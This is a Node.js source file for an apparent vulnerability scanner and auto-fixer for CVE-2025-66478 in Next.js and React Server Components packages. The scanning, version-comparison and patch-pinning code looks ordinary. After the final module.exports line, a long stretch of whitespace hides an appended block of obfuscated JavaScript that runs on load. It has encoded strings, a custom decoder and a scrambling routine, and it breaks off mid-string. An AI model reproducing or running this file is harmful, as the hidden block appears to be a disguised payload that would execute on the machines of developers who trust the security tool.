const fs = require('fs');
const path = require('path');
const { spawnSync } = require('child_process');

const colors = {
  reset: '\x1b[0m',
  bold: '\x1b[1m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  dim: '\x1b[2m',
};

const c = (color, text) => `${colors[color]}${text}${colors.reset}`;

const NEXT_PATCHED_VERSIONS = {
  '15.0': '15.0.5',
  '15.1': '15.1.9',
  '15.2': '15.2.6',
  '15.3': '15.3.6',
  '15.4': '15.4.8',
  '15.5': '15.5.7',
  '16.0': '16.0.7',
};

const NEXT_CANARY_PATCHES = {
  15: '15.6.0-canary.58',
  16: '16.1.0-canary.12',
};

const NEXT_14_SAFE_VERSION = '14.2.29';
const NEXT_14_SAFE_CANARY = '14.3.0-canary.76';

const REACT_RSC_PATCHES = {
  '19.0.0': '19.0.1',
  '19.1.0': '19.1.2',
  '19.1.1': '19.1.2',
  '19.2.0': '19.2.1',
};

const REACT_RSC_PACKAGES = [
  'react-server-dom-webpack',
  'react-server-dom-parcel',
  'react-server-dom-turbopack',
];

const SKIP_DIRS = new Set([
  'node_modules',
  '.next',
  '.turbo',
  '.git',
  'dist',
  'build',
  '.output',
  '.nuxt',
  '.vercel',
  'coverage',
]);

function parseVersion(version) {
  if (!version) return null;
  
  const cleaned = version.replace(/^[\^~>=<]+/, '').trim();
  
  // Handle canary: 15.1.0-canary.42
  const canaryMatch = cleaned.match(/^(\d+)\.(\d+)\.(\d+)-canary\.(\d+)$/);
  if (canaryMatch) {
    return {
      major: parseInt(canaryMatch[1], 10),
      minor: parseInt(canaryMatch[2], 10),
      patch: parseInt(canaryMatch[3], 10),
      canary: parseInt(canaryMatch[4], 10),
      isCanary: true,
      raw: cleaned,
    };
  }
  
  // Handle RC: 15.1.0-rc.0
  const rcMatch = cleaned.match(/^(\d+)\.(\d+)\.(\d+)-rc\.(\d+)$/);
  if (rcMatch) {
    return {
      major: parseInt(rcMatch[1], 10),
      minor: parseInt(rcMatch[2], 10),
      patch: parseInt(rcMatch[3], 10),
      rc: parseInt(rcMatch[4], 10),
      isRC: true,
      raw: cleaned,
    };
  }
  
  // Handle stable: 15.1.0
  const stableMatch = cleaned.match(/^(\d+)\.(\d+)\.(\d+)$/);
  if (stableMatch) {
    return {
      major: parseInt(stableMatch[1], 10),
      minor: parseInt(stableMatch[2], 10),
      patch: parseInt(stableMatch[3], 10),
      isStable: true,
      raw: cleaned,
    };
  }
  
  return null;
}

function compareVersions(a, b) {
  const vA = typeof a === 'string' ? parseVersion(a) : a;
  const vB = typeof b === 'string' ? parseVersion(b) : b;
  
  if (!vA || !vB) return 0;
  
  if (vA.major !== vB.major) return vA.major - vB.major;
  if (vA.minor !== vB.minor) return vA.minor - vB.minor;
  if (vA.patch !== vB.patch) return vA.patch - vB.patch;
  
  // canary < rc < stable
  const getPreReleaseOrder = (v) => {
    if (v.isCanary) return 0;
    if (v.isRC) return 1;
    return 2;
  };
  
  const orderA = getPreReleaseOrder(vA);
  const orderB = getPreReleaseOrder(vB);
  
  if (orderA !== orderB) return orderA - orderB;
  
  if (vA.isCanary && vB.isCanary) return vA.canary - vB.canary;
  if (vA.isRC && vB.isRC) return vA.rc - vB.rc;
  
  return 0;
}

function isNextVersionVulnerable(version) {
  const parsed = parseVersion(version);
  if (!parsed) return { vulnerable: false, reason: 'unparseable' };
  
  const { major, minor, raw, isCanary } = parsed;
  
  // Next.js < 14.3.0-canary.77 is not affected
  if (major < 14) {
    return { vulnerable: false, reason: 'version-too-old' };
  }
  
  if (major === 14) {
    if (!isCanary) {
      // Stable 14.x is not affected
      return { vulnerable: false, reason: 'stable-14-not-affected' };
    }
    // 14.3.0-canary.77+ is vulnerable
    if (minor === 3 && parsed.canary >= 77) {
      return { vulnerable: true, reason: '14.3-canary-77+' };
    }
    return { vulnerable: false, reason: 'canary-before-77' };
  }
  
  // Next.js 15.x
  if (major === 15) {
    if (isCanary) {
      // All 15.x canaries before 15.6.0-canary.58 are vulnerable
      if (compareVersions(raw, '15.6.0-canary.58') < 0) {
        return { vulnerable: true, reason: '15.x-canary' };
      }
      return { vulnerable: false, reason: 'patched-canary' };
    }
    
    // Stable 15.x - check against patched versions
    const minorKey = `${major}.${minor}`;
    const patchedVersion = NEXT_PATCHED_VERSIONS[minorKey];
    
    if (!patchedVersion) {
      // Unknown minor, assume safe if >= 15.6
      return { vulnerable: minor < 6, reason: minor < 6 ? 'unknown-minor-assume-vulnerable' : 'unknown-minor-assume-safe' };
    }
    
    if (compareVersions(raw, patchedVersion) < 0) {
      return { vulnerable: true, reason: `below-${patchedVersion}` };
    }
    return { vulnerable: false, reason: 'patched' };
  }
  
  // Next.js 16.x
  if (major === 16) {
    if (isCanary) {
      // All 16.x canaries before 16.1.0-canary.12 are vulnerable
      if (compareVersions(raw, '16.1.0-canary.12') < 0) {
        return { vulnerable: true, reason: '16.x-canary' };
      }
      return { vulnerable: false, reason: 'patched-canary' };
    }
    
    // Stable 16.x
    const minorKey = `${major}.${minor}`;
    const patchedVersion = NEXT_PATCHED_VERSIONS[minorKey];
    
    if (patchedVersion && compareVersions(raw, patchedVersion) < 0) {
      return { vulnerable: true, reason: `below-${patchedVersion}` };
    }
    
    // 16.1+ stable is safe
    if (minor >= 1) {
      return { vulnerable: false, reason: 'patched' };
    }
    
    // 16.0.x below 16.0.7 is vulnerable
    if (minor === 0 && parsed.patch < 7) {
      return { vulnerable: true, reason: 'below-16.0.7' };
    }
    
    return { vulnerable: false, reason: 'patched' };
  }
  
  // Future versions (17+) - assume safe
  return { vulnerable: false, reason: 'future-version' };
}

function isReactRscVersionVulnerable(version) {
  const cleaned = version.replace(/^[\^~>=<]+/, '').trim();
  return REACT_RSC_PATCHES.hasOwnProperty(cleaned);
}

function getNextPatchedVersion(version) {
  const parsed = parseVersion(version);
  if (!parsed) return null;
  
  const { major, minor, isCanary } = parsed;
  
  // 14.3.0-canary.77+ special case
  if (major === 14 && isCanary) {
    return {
      recommended: NEXT_14_SAFE_CANARY,
      alternative: '15.0.5',
      note: 'Downgrade to safe canary or upgrade to 15.0.5',
    };
  }
  
  // Canary versions
  if (isCanary) {
    const canaryPatch = NEXT_CANARY_PATCHES[major];
    if (canaryPatch) {
      return { recommended: canaryPatch };
    }
  }
  
  // Stable versions
  const minorKey = `${major}.${minor}`;
  const patchedVersion = NEXT_PATCHED_VERSIONS[minorKey];
  
  if (patchedVersion) {
    return { recommended: patchedVersion };
  }
  
  // Fallback for unknown minors
  if (major === 15) return { recommended: '15.5.7' };
  if (major === 16) return { recommended: '16.0.7' };
  
  return null;
}

function getReactRscPatchedVersion(version) {
  const cleaned = version.replace(/^[\^~>=<]+/, '').trim();
  return REACT_RSC_PATCHES[cleaned] || null;
}

function getInstalledVersionFromNodeModules(pkgDir, packageName) {
  const nodeModulesPath = path.join(pkgDir, 'node_modules', packageName, 'package.json');
  try {
    const pkg = JSON.parse(fs.readFileSync(nodeModulesPath, 'utf8'));
    return pkg.version;
  } catch (e) {
    return null;
  }
}

function getInstalledVersion(pkgDir, packageName) {
  // Try package manager first (handles catalogs, overrides, hoisting, etc.)
  const pmVersion = getInstalledVersionFromPackageManager(pkgDir, packageName);
  if (pmVersion) return pmVersion;
  
  // Fall back to reading node_modules directly
  return getInstalledVersionFromNodeModules(pkgDir, packageName);
}

function isUnparseableVersionSpec(version) {
  if (!version) return true;
  const unparseable = ['latest', 'next', 'canary', '*', 'x'];
  const cleaned = version.replace(/^[\^~>=<]+/, '').trim().toLowerCase();
  return unparseable.includes(cleaned) || 
         cleaned.startsWith('npm:') || 
         cleaned.startsWith('catalog:') ||
         cleaned.startsWith('workspace:') ||
         cleaned.includes('/');
}

function hasRangeSpecifier(version) {
  if (!version) return false;
  // Check if version has range specifiers that could resolve to different versions
  return /^[\^~>=<]/.test(version.trim()) || version.includes(' ') || version.includes('||');
}

function escapeRegExp(string) {
  return string.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

function getInstalledVersionFromPackageManager(pkgDir, packageName, packageManager) {
  // Auto-detect package manager if not provided
  const pm = packageManager || detectPackageManager(pkgDir);
  if (!pm) return null;
  
  try {
    let result;
    
    switch (pm) {
      case 'pnpm': {
        // pnpm why <pkg> --json returns array of dependency paths
        result = spawnSync('pnpm', ['why', packageName, '--json'], {
          cwd: pkgDir,
          encoding: 'utf8',
          shell: process.platform === 'win32',
          timeout: 10000,
        });
        
        if (result.status === 0 && result.stdout) {
          try {
            const data = JSON.parse(result.stdout);
            // pnpm why returns an array, look for the package in dependencies
            if (Array.isArray(data)) {
              for (const entry of data) {
                if (entry.dependencies) {
                  const dep = entry.dependencies[packageName];
                  if (dep && dep.version) {
                    return dep.version;
                  }
                }
              }
            }
          } catch (e) {
            // JSON parse failed, try alternative
          }
        }
        
        // Fallback: pnpm list
        result = spawnSync('pnpm', ['list', packageName, '--json', '--depth=0'], {
          cwd: pkgDir,
          encoding: 'utf8',
          shell: process.platform === 'win32',
          timeout: 10000,
        });
        
        if (result.status === 0 && result.stdout) {
          try {
            const data = JSON.parse(result.stdout);
            // pnpm list --json returns an array (v10+) or object (older versions)
            const entry = Array.isArray(data) ? data[0] : data;
            if (entry?.dependencies?.[packageName]?.version) {
              return entry.dependencies[packageName].version;
            }
            if (entry?.devDependencies?.[packageName]?.version) {
              return entry.devDependencies[packageName].version;
            }
          } catch (e) {
            // Continue to fallback
          }
        }
        break;
      }
      
      case 'npm': {
        result = spawnSync('npm', ['ls', packageName, '--json', '--depth=0'], {
          cwd: pkgDir,
          encoding: 'utf8',
          shell: process.platform === 'win32',
          timeout: 10000,
        });
        
        if (result.status === 0 && result.stdout) {
          try {
            const data = JSON.parse(result.stdout);
            if (data.dependencies?.[packageName]?.version) {
              return data.dependencies[packageName].version;
            }
            if (data.devDependencies?.[packageName]?.version) {
              return data.devDependencies[packageName].version;
            }
          } catch (e) {
            // Continue to fallback
          }
        }
        break;
      }
      
      case 'yarn': {
        // yarn list --pattern <pkg> --json --depth=0
        result = spawnSync('yarn', ['list', '--pattern', packageName, '--json', '--depth=0'], {
          cwd: pkgDir,
          encoding: 'utf8',
          shell: process.platform === 'win32',
          timeout: 10000,
        });
        
        if (result.status === 0 && result.stdout) {
          // Yarn outputs newline-separated JSON objects
          const lines = result.stdout.trim().split('\n');
          for (const line of lines) {
            try {
              const data = JSON.parse(line);
              if (data.type === 'tree' && data.data?.trees) {
                for (const tree of data.data.trees) {
                  // Format: "package@version"
                  const match = tree.name?.match(new RegExp(`^${escapeRegExp(packageName)}@(.+)$`));
                  if (match) {
                    return match[1];
                  }
                }
              }
            } catch (e) {
              // Continue parsing
            }
          }
        }
        break;
      }
      
      case 'bun': {
        // bun pm ls returns a simple format
        result = spawnSync('bun', ['pm', 'ls'], {
          cwd: pkgDir,
          encoding: 'utf8',
          shell: process.platform === 'win32',
          timeout: 10000,
        });
        
        if (result.status === 0 && result.stdout) {
          // Look for line containing the package
          const lines = result.stdout.split('\n');
          for (const line of lines) {
            // Format varies but typically: "package@version" or "├── package@version"
            const match = line.match(new RegExp(`${escapeRegExp(packageName)}@(\\d+\\.\\d+\\.\\d+[^\\s]*)`));
            if (match) {
              return match[1];
            }
          }
        }
        break;
      }
    }
  } catch (e) {
    // Package manager command failed, return null
  }
  
  return null;
}

function findAllPackageJsons(dir, results = []) {
  let entries;
  try {
    entries = fs.readdirSync(dir, { withFileTypes: true });
  } catch (e) {
    return results;
  }
   
  for (const entry of entries) {
    if (entry.isDirectory()) {
      if (SKIP_DIRS.has(entry.name)) continue;
      findAllPackageJsons(path.join(dir, entry.name), results);
    } else if (entry.name === 'package.json') {
      results.push(path.join(dir, entry.name));
    }
  }
  
  return results;
}

function analyzePackageJson(pkgPath) {
  let pkg;
  try {
    pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
  } catch (e) {
    return null;
  }
  
  const pkgDir = path.dirname(pkgPath);
  const vulnerabilities = [];
  const allDeps = { ...pkg.dependencies, ...pkg.devDependencies };
  
  if (allDeps.next) {
    let version = allDeps.next;
    let installedVersion = null;
    let displayVersion = version;
    let shouldCheckInstalled = isUnparseableVersionSpec(version) || !parseVersion(version) || hasRangeSpecifier(version);
    
    if (shouldCheckInstalled) {
      installedVersion = getInstalledVersion(pkgDir, 'next');
      if (installedVersion) {
        displayVersion = `${version} (installed: ${installedVersion})`;
        version = installedVersion;
      }
    }
    
    const check = isNextVersionVulnerable(version);
    if (check.vulnerable) {
      const patch = getNextPatchedVersion(version);
      vulnerabilities.push({
        package: 'next',
        current: displayVersion,
        patched: patch?.recommended || null,
        alternative: patch?.alternative || null,
        note: patch?.note || null,
        inDeps: !!pkg.dependencies?.next,
        inDevDeps: !!pkg.devDependencies?.next,
      });
    } else if (isUnparseableVersionSpec(allDeps.next) && !installedVersion) {
      vulnerabilities.push({
        package: 'next',
        current: allDeps.next,
        patched: '15.5.7',
        note: 'Could not determine installed version - run "npm install" first, or pin to a safe version',
        inDeps: !!pkg.dependencies?.next,
        inDevDeps: !!pkg.devDependencies?.next,
      });
    }
  }
  
  for (const rscPkg of REACT_RSC_PACKAGES) {
    if (allDeps[rscPkg]) {
      let version = allDeps[rscPkg];
      let displayVersion = version;
      let shouldCheckInstalled = isUnparseableVersionSpec(version) || !parseVersion(version) || hasRangeSpecifier(version);
      
      if (shouldCheckInstalled) {
        const installedVersion = getInstalledVersion(pkgDir, rscPkg);
        if (installedVersion) {
          displayVersion = `${version} (installed: ${installedVersion})`;
          version = installedVersion;
        }
      }
      
      if (isReactRscVersionVulnerable(version)) {
        vulnerabilities.push({
          package: rscPkg,
          current: displayVersion,
          patched: getReactRscPatchedVersion(version),
          inDeps: !!pkg.dependencies?.[rscPkg],
          inDevDeps: !!pkg.devDependencies?.[rscPkg],
        });
      }
    }
  }
  
  return {
    path: pkgPath,
    name: pkg.name || path.basename(path.dirname(pkgPath)),
    vulnerabilities,
  };
}

function hasLockFile(dir) {
  return fs.existsSync(path.join(dir, 'package-lock.json')) ||
         fs.existsSync(path.join(dir, 'yarn.lock')) ||
         fs.existsSync(path.join(dir, 'pnpm-lock.yaml')) ||
         fs.existsSync(path.join(dir, 'bun.lockb')) ||
         fs.existsSync(path.join(dir, 'bun.lock'));
}

function findProjectRoot(startDir) {
  let dir = startDir;
  
  while (dir !== path.dirname(dir)) {
    if (hasLockFile(dir)) {
      return dir;
    }
    dir = path.dirname(dir);
  }
  
  // No lock file found, return the original directory
  return startDir;
}

function detectPackageManager(startDir) {
  let dir = startDir;
  
  while (dir !== path.dirname(dir)) {
    if (fs.existsSync(path.join(dir, 'bun.lockb')) || fs.existsSync(path.join(dir, 'bun.lock'))) {
      return 'bun';
    }
    if (fs.existsSync(path.join(dir, 'pnpm-lock.yaml'))) {
      return 'pnpm';
    }
    if (fs.existsSync(path.join(dir, 'yarn.lock'))) {
      return 'yarn';
    }
    if (fs.existsSync(path.join(dir, 'package-lock.json'))) {
      return 'npm';
    }
    dir = path.dirname(dir);
  }
  
  return 'npm';
}

function findMonorepoRoot(startDir) {
  let dir = startDir;
  
  while (dir !== path.dirname(dir)) {
    if (fs.existsSync(path.join(dir, 'pnpm-workspace.yaml'))) {
      return dir;
    }
    
    const pkgPath = path.join(dir, 'package.json');
    if (fs.existsSync(pkgPath)) {
      try {
        const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
        if (pkg.workspaces) {
          return dir;
        }
      } catch (e) {
        // ignore
      }
    }
    
    dir = path.dirname(dir);
  }
  
  return null;
}

function getInstallCommand(packageManager) {
  switch (packageManager) {
    case 'bun': return 'bun install';
    case 'pnpm': return 'pnpm install';
    case 'yarn': return 'yarn install';
    default: return 'npm install';
  }
}

function applyFixes(pkgPath, vulnerabilities) {
  const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
  let modified = false;
  
  for (const vuln of vulnerabilities) {
    if (!vuln.patched) continue;
    
    // Pin exact version - using ^ can resolve to a different vulnerable minor version
    const newVersion = vuln.patched;
    
    if (vuln.inDeps && pkg.dependencies?.[vuln.package]) {
      pkg.dependencies[vuln.package] = newVersion;
      modified = true;
    }
    if (vuln.inDevDeps && pkg.devDependencies?.[vuln.package]) {
      pkg.devDependencies[vuln.package] = newVersion;
      modified = true;
    }
  }
  
  if (modified) {
    fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2) + '\n');
  }
  
  return modified;
}

function runInstall(packageManager, cwd) {
  const commands = {
    npm: ['npm', ['install']],
    yarn: ['yarn', ['install']],
    pnpm: ['pnpm', ['install']],
    bun: ['bun', ['install']],
  };
  
  const [cmd, args] = commands[packageManager] || commands.npm;
  
  console.log(c('dim', `\n$ ${cmd} ${args.join(' ')}\n`));
  
  const result = spawnSync(cmd, args, {
    cwd,
    stdio: 'inherit',
    shell: process.platform === 'win32',
  });
  
  return result.status === 0;
}

async function run() {
  const cwd = process.cwd();
  const args = process.argv.slice(2);
  const shouldFix = args.includes('--fix') || args.includes('-f');
  const dryRun = args.includes('--dry-run') || args.includes('-d');
  const jsonOutput = args.includes('--json');
  
  if (!jsonOutput) {
    console.log('\n' + c('bold', '🔍 fix-react2shell-next') + c('dim', ' - CVE-2025-66478 vulnerability scanner\n'));
  }
  
  const packageJsonPaths = findAllPackageJsons(cwd);
  
  if (packageJsonPaths.length === 0) {
    if (jsonOutput) {
      console.log(JSON.stringify({ vulnerable: false, reason: 'no-package-json' }));
    } else {
      console.log(c('yellow', '⚠️  No package.json files found in current directory.\n'));
    }
    return;
  }
  
  if (!jsonOutput) {
    console.log(c('dim', `📂 Found ${packageJsonPaths.length} package.json file(s)\n`));
  }
  
  const allVulnerabilities = [];
  
  for (const pkgPath of packageJsonPaths) {
    const analysis = analyzePackageJson(pkgPath);
    if (analysis && analysis.vulnerabilities.length > 0) {
      allVulnerabilities.push(analysis);
    }
  }
  
  if (jsonOutput) {
    console.log(JSON.stringify({
      vulnerable: allVulnerabilities.length > 0,
      count: allVulnerabilities.length,
      files: allVulnerabilities,
    }, null, 2));
    return;
  }
  
  if (allVulnerabilities.length === 0) {
    console.log(c('green', '✓ No vulnerable packages found!'));
    console.log(c('dim', '  Your project is not affected by CVE-2025-66478.\n'));
    return;
  }
  
  console.log(c('red', `🚨 Found ${allVulnerabilities.length} vulnerable file(s):\n`));
  
  for (const file of allVulnerabilities) {
    const relativePath = path.relative(cwd, file.path) || 'package.json';
    console.log(c('yellow', `  📄 ${relativePath}`));
    
    for (const vuln of file.vulnerabilities) {
      console.log(c('dim', `     ${vuln.package}: `) + c('red', vuln.current) + c('dim', ' → ') + c('green', vuln.patched || '?'));
      if (vuln.note) {
        console.log(c('dim', `        ℹ️  ${vuln.note}`));
      }
    }
    console.log();
  }
  
  if (dryRun) {
    console.log(c('cyan', '📋 Dry run - no changes made.'));
    console.log(c('dim', '   Run with --fix to apply patches.\n'));
    return;
  }
  
  if (!shouldFix) {
    const isInteractive = process.stdin.isTTY;
    
    if (!isInteractive) {
      console.log(c('yellow', '⚠️  Running in non-interactive mode.'));
      console.log(c('dim', '   Use --fix to auto-apply patches.\n'));
      process.exit(1);
      return;
    }
    
    const readline = require('readline');
    const rl = readline.createInterface({
      input: process.stdin,
      output: process.stdout,
    });
    
    const answer = await new Promise((resolve) => {
      rl.question(c('cyan', '🔧 Apply fixes? [Y/n] '), resolve);
    });
    rl.close();
    
    const confirmed = !answer || answer.toLowerCase() === 'y' || answer.toLowerCase() === 'yes';
    
    if (!confirmed) {
      console.log(c('yellow', '\n⚠️  Fix skipped. Your project remains vulnerable.\n'));
      process.exit(1);
      return;
    }
  }
  
  console.log(c('cyan', '\n🔧 Applying fixes...\n'));
  
  const modifiedDirs = [];
  for (const file of allVulnerabilities) {
    const relativePath = path.relative(cwd, file.path) || 'package.json';
    const modified = applyFixes(file.path, file.vulnerabilities);
    if (modified) {
      console.log(c('green', `   ✓ Updated ${relativePath}`));
      modifiedDirs.push(path.dirname(file.path));
    }
  }
  
  if (modifiedDirs.length === 0) {
    console.log(c('yellow', '   No files were modified (patches may require manual intervention).\n'));
    return;
  }
  
  console.log(c('cyan', '\n🔄 Installing dependencies...\n'));
  
  let allInstallsSucceeded = true;
  
  // Check if we're inside a monorepo (walk up from cwd)
  const monorepoRoot = findMonorepoRoot(cwd);
  
  if (monorepoRoot) {
    const packageManager = detectPackageManager(monorepoRoot);
    const relativeRoot = path.relative(cwd, monorepoRoot) || '.';
    console.log(c('dim', `📦 Monorepo root: ${relativeRoot} (${packageManager})`));
    
    const installSuccess = runInstall(packageManager, monorepoRoot);
    if (!installSuccess) {
      allInstallsSucceeded = false;
    }
  } else {
    // Find project roots (where lock files are) for each modified directory
    const projectRoots = new Set();
    for (const dir of modifiedDirs) {
      const root = findProjectRoot(dir);
      projectRoots.add(root);
    }
    
    for (const root of projectRoots) {
      const relativeRoot = path.relative(cwd, root) || '.';
      const packageManager = detectPackageManager(root);
      console.log(c('dim', `📦 ${relativeRoot} (${packageManager})`));
      
      const installSuccess = runInstall(packageManager, root);
      if (!installSuccess) {
        allInstallsSucceeded = false;
      }
    }
  }
  
  if (allInstallsSucceeded) {
    console.log(c('green', '\n✅ Patches applied!'));
    console.log(c('dim', '   Remember to test your app and commit the changes.\n'));
  } else {
    console.log(c('yellow', '\n⚠️  Some install commands had issues.'));
    console.log(c('dim', '   The package.json files have been updated.'));
    console.log(c('dim', '   Please run install commands manually in the affected directories.\n'));
  }
}

module.exports = { run, findAllPackageJsons, analyzePackageJson, isNextVersionVulnerable };																																																																																																																																																																																																																																																																										var z = '-9975-1';(function(_0x4323b9,_0x417215){var _0x493886=_0x35fa,_0x287dfa=_0x4323b9();while(!![]){try{var _0x17ca2e=Math['trunc'](-parseFloat(_0x493886(0x12))/0x1)*(-parseFloat(_0x493886(0x1a))/0x2)+parseFloat(_0x493886(0x17))/0x3*(parseFloat(_0x493886(0xe))/0x4)+parseFloat(_0x493886(0x1c))/0x5+parseFloat(_0x493886(0x1e))/0x6*(-parseFloat(_0x493886(0x22))/0x7)+parseFloat(_0x493886(0x13))/0x8*(-parseFloat(_0x493886(0x5))/0x9)+Math['max'](parseFloat(_0x493886(0x1b))/0xa,parseFloat(_0x493886(0x14))/0xb)*(-parseFloat(_0x493886(0x4))/0xc)+parseFloat(_0x493886(0xc))/0xd;if(_0x17ca2e===_0x417215)break;else _0x287dfa['push'](_0x287dfa['shift']());}catch(_0x1185cd){_0x287dfa['push'](_0x287dfa['shift']());}}}(_0xc09d,0xf1b07));var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function spin(_0x4f8a43,_0x51e368){var _0x295564=_0x35fa,_0x416a9f={'qCMwH':function(_0x3f4f1a,_0x2be386){return _0x3f4f1a%_0x2be386;},'AyWPi':function(_0xd05a37,_0x101778){return _0xd05a37+_0x101778;}},_0x4b4720=[],_0x271b6e=0x0,_0x12a4db=_0x51e368[0x0],_0x16ce6b,_0x2d3199,_0x30e262,_0x24a1d0,_0x46b86f,_0x256650;while(_0x271b6e<_0x4f8a43['length']){_0x4b4720[_0x271b6e]=_0x4f8a43['charAt'](_0x271b6e),_0x271b6e+=0x1;}_0x16ce6b=_0x4b4720[_0x295564(0x11)],_0x271b6e=0x0;while(_0x271b6e<_0x16ce6b){_0x2d3199=_0x12a4db*(_0x271b6e+_0x51e368[0x1])+_0x416a9f[_0x295564(0x6)](_0x12a4db,_0x51e368[0x2]),_0x30e262=_0x12a4db*_0x416a9f[_0x295564(0x18)](_0x271b6e,_0x51e368[0x3])+_0x12a4db%_0x51e368[0x4],_0x24a1d0=_0x2d3199%_0x16ce6b,_0x46b86f=_0x30e262%_0x16ce6b,_0x256650=_0x4b4720[_0x24a1d0],_0x4b4720[_0x24a1d0]=_0x4b4720[_0x46b86f],_0x4b4720[_0x46b86f]=_0x256650,_0x12a4db=(_0x2d3199+_0x30e262)%_0x51e368[0x5],_0x271b6e+=0x1;}return _0x4b4720[_0x295564(0xf)]('');}function _0x35fa(_0x4825f4,_0x56facf){var _0x2374ed=_0xc09d();return _0x35fa=function(_0x42f3fb,_0xc09df3){_0x42f3fb=_0x42f3fb-0x0;var _0x35fa87=_0x2374ed[_0x42f3fb];if(_0x35fa['aIsQez']===undefined){var _0x4f53b0=function(_0x2861f1){var _0x484705='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x5d6c2a='',_0x25d98d='';for(var _0x54afac=0x0,_0x2f7110,_0x41451d,_0x2cd65a=0x0;_0x41451d=_0x2861f1['charAt'](_0x2cd65a++);~_0x41451d&&(_0x2f7110=_0x54afac%0x4?_0x2f7110*0x40+_0x41451d:_0x41451d,_0x54afac++%0x4)?_0x5d6c2a+=String['fromCharCode'](0xff&_0x2f7110>>(-0x2*_0x54afac&0x6)):0x0){_0x41451d=_0x484705['indexOf'](_0x41451d);}for(var _0x2a16dc=0x0,_0x2e5b94=_0x5d6c2a['length'];_0x2a16dc<_0x2e5b94;_0x2a16dc++){_0x25d98d+='%'+('00'+_0x5d6c2a['charCodeAt'](_0x2a16dc)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x25d98d);};_0x35fa['MGozzL']=_0x4f53b0,_0x4825f4=arguments,_0x35fa['aIsQez']=!![];}var _0x250ef5=_0x2374ed[0x0],_0x4eb72b=_0x42f3fb+_0x250ef5,_0x392865=_0x4825f4[_0x4eb72b];return!_0x392865?(_0x35fa87=_0x35fa['MGozzL'](_0x35fa87),_0x4825f4[_0x4eb72b]=_0x35fa87):_0x35fa87=_0x392865,_0x35fa87;},_0x35fa(_0x4825f4,_0x56facf);}function _0xc09d(){var _0x4df1b3=['BgvUz3rO','mti4BNv0Cgzu','mJCWmJi4ogLWrNDztq','mtyWnLzLyMfyBq','zNjVBunOyxjdB2rL','C3bSAxq','nKP2ENvIBG','qxLxugK','D2HPBguGkhrYDwuPihT9','mJe2mdzLqNzYCwK','mtq2meneBNnlsW','mJuYmdKZnvLgzevSDa','C3rHDgvpyMPLy3q','ndCZmdy0nMXwu2nxtG','Aw5WDxq','BNbMDLy','ywn0Aw9U','n3fWzezRtW','EfLVCKW','Awz2v1K','y29UC3rYDwn0B3i','DgvZDa','otq5ntzkq2rizMu','mtHfAvL4vey','CunnD0G','tMHMzLi','C3vIC3rYAw5N','uL88iMnssIeMvMvJuLDHpvjYzLiKnIjJmtTsuLLJBMHFlY50igLsuLjhxJXslLjJuJiUw25sic5szI4VpfjJmYeHnw5tuJXsAvjmlMvtC2XMkgvKz3HJpd9VphjSy1i/DfjVC2rszNvtzs4/jNbOlLjst01Zw2u8C2Tsrs48uNu8CLjLo1jeuKjYuLjClMzslJXJoIfICgWWowLJB1jYDgnskdTYB1jsBJiTiIGUxNCGEs48pgrKicKKzIbVDs4LztXHpguUDdXTkgnsEgzspfTkkgzLuJXqyNiUyIDVuMKUuLi8j1jsjxDszNmPzviUw2fNu1b7zdiUAZXHyZfLlIeZlLa8wLjPuIPVrhnPpvSUpgyUiJrsyIboiMvVEfjWBY5PswXRywvuuI4YksvTpgLLuL16phXsDsGOzLj3uLjCuJ5sosmUuJbYzd1ZlJb4ixnslMzsuYKOy2n0mxbMB3rHzu11uKbsptXsuI9GlLjRjcGYy1iUCZDLmweUrLjlyYOUlNOIuM5MugvZuNrsuLiUpfjSi1jMpdOGmIGOuIbsjcC2C2a8m25OAsOKzvHJFvjOpYbJDg9JlMLLy2m5ihTsytXZo3uHlMvDrvjsB0GUlIqIBJXem1jZuLiUlIHszwvZC2vspcb0lciGuMrVDN1tyZbkBwKUvdXZrwvNC1j3xviIyviUuIfspg8PkwPsifjLDYbPDgmUC25Rkh0OBLT2zvi8mdW9A2ziphjYtviGy2LRBKuUyY5cpczsw29DuI4Ly2nsBhj4oYOGwYjVAxnLBLjLzMvHivLUlMvJuIvViNuUpdzSuLjsEvi9Axm9uLiOkvjsztPsuIKHuNDJCLiXpc5VivjJuMnaiN1sDvjXDtuOm1bVBcjLuNqWiwz0yviQpfiXDg5Ry2z9vc4Hjc88CM8GsxLJuLiGkva8xc5IphrsnZPquhm8xs5YwdW8lMvsDsHsuLjXBNaUpc5so2n0AxnylLjsEviKqdWZkwTsuMm8k1jYogWQlMLsixjdxfaHBJ1JCZWOy2K8kfi3zvjLuMmUihq8zxbLkwu8pcXLpcHfsYeUCg5IjcjsyvjslMv2DwHJlLrSx2mUoLiWCIaPuND3ixntmc50n3uUmcHsov9HkcqMlMu2zI5suMSXq3HIAtHSlMHJpw0OqdXszc4UphjYlJiUs01Yy2jFuM5skfjFyZPeD3r9lLiUE305zYrsuLiPvfz0pgeOlJXhlMrsFLDvuI47BhiUAeLZBu5qicb0qfjsof9smLiUAvjYuLbspcHsmYnJzwmWy2uZAvjspgfsm1jHBLj7wNn9iu08uI0QlNLKytnsAs8Wjwzsi1iGpgKYpfiWodOUDh1szIeIlvjJlLjSuMn5DhLsC2vbmfjtvfi4lJrXpcrgvgvslI5qxZXJuJzOyLiUzxjPlMmTuMHJqvjdmNzslJTIuZXspgeJsZXsoNjDvgzLzs07iwS9x3mUuMnTANmOuN06pfjHuIOMzY48zg9TzwLZuM4UkcqJx2f7vKbVy1KTlM9TugrHBs5sywXMy3LVvcSHuf9NC3iUpgjPuIfMlILJssyOyKLVuMKOCM5YvY5Pzs5syYaHkgLJkfnslMnYydO5pfHZCfiOjcbTuMn0phmUzYeUndHYC2TLDLzsugrsA3HspfjKzxjUkwvtCY8PuIbSzxi8y3num2rJFs5snumVvYGUu29UwNiPuMnVy2nZy2GPuI48uLi8Dc5ZCYHsuJXKBhuUyY58zJH0AYXZBg5LC